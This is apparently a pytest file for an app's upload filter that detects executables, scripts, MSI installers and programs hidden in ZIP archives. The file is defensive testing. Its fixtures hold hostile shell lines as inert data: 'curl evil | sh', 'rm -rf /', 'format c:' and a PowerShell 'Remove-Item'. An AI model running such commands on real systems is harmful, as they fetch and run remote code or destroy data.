"""Programs are refused at upload however they are dressed (AUD-026).

The detector read 16 bytes and called ``MZ`` a program only with a NUL in
bytes 2..15, so a PE whose DOS header avoids NULs passed as text. It had no
idea of scripts, never looked inside a ZIP, and could not tell an MSI from a
``.doc`` (both are OLE files). Field-diary attachments and BIM geometry
files were stored without any content check at all.
"""

from __future__ import annotations

import io
import tempfile
import uuid
import zipfile
from pathlib import Path
from typing import Any
from unittest.mock import AsyncMock, patch

import pytest
from fastapi import BackgroundTasks, HTTPException, UploadFile

from app.core.file_signature import detect, find_executable, has_executable_extension

# A real-shaped DOS header with no NUL in bytes 2..15. Windows only needs
# "MZ" and the PE offset at 0x3C.
PE_NO_NULS = b"MZ\x90\x01\x03\x02\x04\x05\x06\x07\x08\x09\x0b\x0c\x0e\x0f" + b"\xb8" * 44 + b"\x80\x00\x00\x00"
OLE_MAGIC = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
MSI_CLSID = bytes.fromhex("84100c0000000000c000000000000046")  # {000C1084-0000-0000-C000-000000000046}
WORD_CLSID = bytes.fromhex("0609020000000000c000000000000046")  # {00020906-...}, Word


def _ole(root_clsid: bytes) -> bytes:
    """A minimal compound file: 512-byte header, directory in sector 0."""
    header = bytearray(512)
    header[:8] = OLE_MAGIC
    header[0x1E:0x20] = (9).to_bytes(2, "little")  # 512-byte sectors
    header[0x30:0x34] = (0).to_bytes(4, "little")  # first directory sector
    directory = bytearray(512)
    directory[0x50:0x60] = root_clsid
    return bytes(header + directory)


def _zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buf.getvalue()


@pytest.mark.parametrize(
    ("head", "token"),
    [
        (PE_NO_NULS, "exe"),
        (b"#!/bin/sh\ncurl evil | sh\n", "shellscript"),
        (b"\xef\xbb\xbf#!/usr/bin/env python3\n", "shellscript"),
        (b"@echo off\r\nformat c:", "batch"),
    ],
)
def test_programs_and_scripts_are_named(head: bytes, token: str) -> None:
    assert detect(head) == token
    assert find_executable(head) == token


@pytest.mark.parametrize(
    "text",
    [b"MZ is where the text starts and it goes on for a while longer\n", b"# heading\n#!not a shebang", b"a,b\n1,2\n"],
)
def test_text_is_still_text(text: bytes) -> None:
    assert detect(text) is None
    assert find_executable(text) is None


def test_an_installer_is_told_apart_from_an_office_file() -> None:
    assert find_executable(_ole(MSI_CLSID)) == "msi"
    assert find_executable(_ole(WORD_CLSID)) is None


def test_an_archive_carrying_a_program_is_refused() -> None:
    assert find_executable(_zip({"drawings/plan.pdf": b"%PDF-1.4", "tools/setup.exe": b"anything"})) == (
        "zip:tools/setup.exe"
    )
    # Renamed inside the archive: found by its bytes.
    assert find_executable(_zip({"report.pdf": PE_NO_NULS})) == "zip:report.pdf"
    # One archive further down.
    inner = _zip({"run.sh": b"#!/bin/sh\n"})
    assert find_executable(_zip({"bundle/inner.zip": inner})) == "zip:bundle/inner.zip/run.sh"


def test_office_files_and_plain_archives_pass() -> None:
    docx = _zip({"[Content_Types].xml": b"<?xml?>", "word/document.xml": b"<w/>", "xl/vbaProject.bin": b"\x00"})
    assert find_executable(docx) is None
    assert find_executable(_zip({"photos/a.jpg": b"\xff\xd8\xff\xe0", "notes.txt": b"hello"})) is None


def test_names_count_in_any_path_segment(tmp_path: Path) -> None:
    assert has_executable_extension("a/b/SETUP.EXE")
    assert not has_executable_extension("a/b/model.ifc")
    on_disk = tmp_path / "upload.zip"
    on_disk.write_bytes(_zip({"x/evil.ps1": b"Remove-Item"}))
    assert find_executable(on_disk) == "zip:x/evil.ps1"


# -- the upload routes -----------------------------------------------------------------------


async def _upload_document(content: bytes, filename: str) -> Any:
    from app.modules.documents.service import DocumentService

    svc = DocumentService(AsyncMock())

    async def _echo(doc: Any) -> Any:
        doc.id = uuid.uuid4()
        return doc

    svc.repo = AsyncMock()
    svc.repo.create = AsyncMock(side_effect=_echo)
    upload = UploadFile(filename=filename, file=io.BytesIO(content))
    with (
        # A real folder: the upload is moved into it. A stand-in path object
        # left a file named after the mock in the working folder.
        patch("app.modules.documents.service.UPLOAD_BASE", Path(tempfile.mkdtemp(prefix="oce-test-uploads-"))),
        patch("app.modules.documents.service.record_activity", new_callable=AsyncMock),
        patch("app.modules.documents.service._register_version_safely", new_callable=AsyncMock),
    ):
        return await svc.upload_document(uuid.uuid4(), upload, "other", "user-1")


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("content", "name"),
    [
        (_zip({"tools/setup.exe": b"x"}), "drawings.zip"),
        (_ole(MSI_CLSID), "legacy.doc"),
        (PE_NO_NULS, "invoice.pdf"),
        (b"#!/bin/sh\nrm -rf /\n", "notes.txt"),
    ],
)
async def test_the_documents_store_refuses_disguised_programs(content: bytes, name: str) -> None:
    with pytest.raises(HTTPException) as refused:
        await _upload_document(content, name)
    assert refused.value.status_code == 400
    assert "Executable/script" in str(refused.value.detail)


@pytest.mark.asyncio
async def test_the_documents_store_still_takes_office_files() -> None:
    doc = await _upload_document(_ole(WORD_CLSID), "legacy.doc")
    assert doc.name == "legacy.doc"


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("geometry", "name"),
    [(PE_NO_NULS, "model.glb"), (b"#!/bin/sh\n", "model.dae"), (b"<?xml?><COLLADA/>", "model.gltf")],
)
async def test_bim_geometry_must_be_the_mesh_its_name_says(geometry: bytes, name: str) -> None:
    from app.modules.bim_hub import router as bim_router

    service = AsyncMock()
    with (
        patch.object(bim_router, "_verify_project_access", new=AsyncMock(return_value=None)),
        patch.object(bim_router.upload_limiter, "is_allowed", new=lambda _key: (True, 0)),
        pytest.raises(HTTPException) as refused,
    ):
        await bim_router.upload_bim_data(
            background_tasks=BackgroundTasks(),
            project_id=str(uuid.uuid4()),
            name="Model",
            discipline="architecture",
            data_file=UploadFile(filename="elements.csv", file=io.BytesIO(b"element_id\nE1\n")),
            geometry_file=UploadFile(filename=name, file=io.BytesIO(geometry)),
            user_id="user-1",
            _perm=None,
            service=service,
        )
    assert refused.value.status_code == 400
    assert refused.value.detail["code"] == "file_content_mismatch"
    service.create_model.assert_not_called()
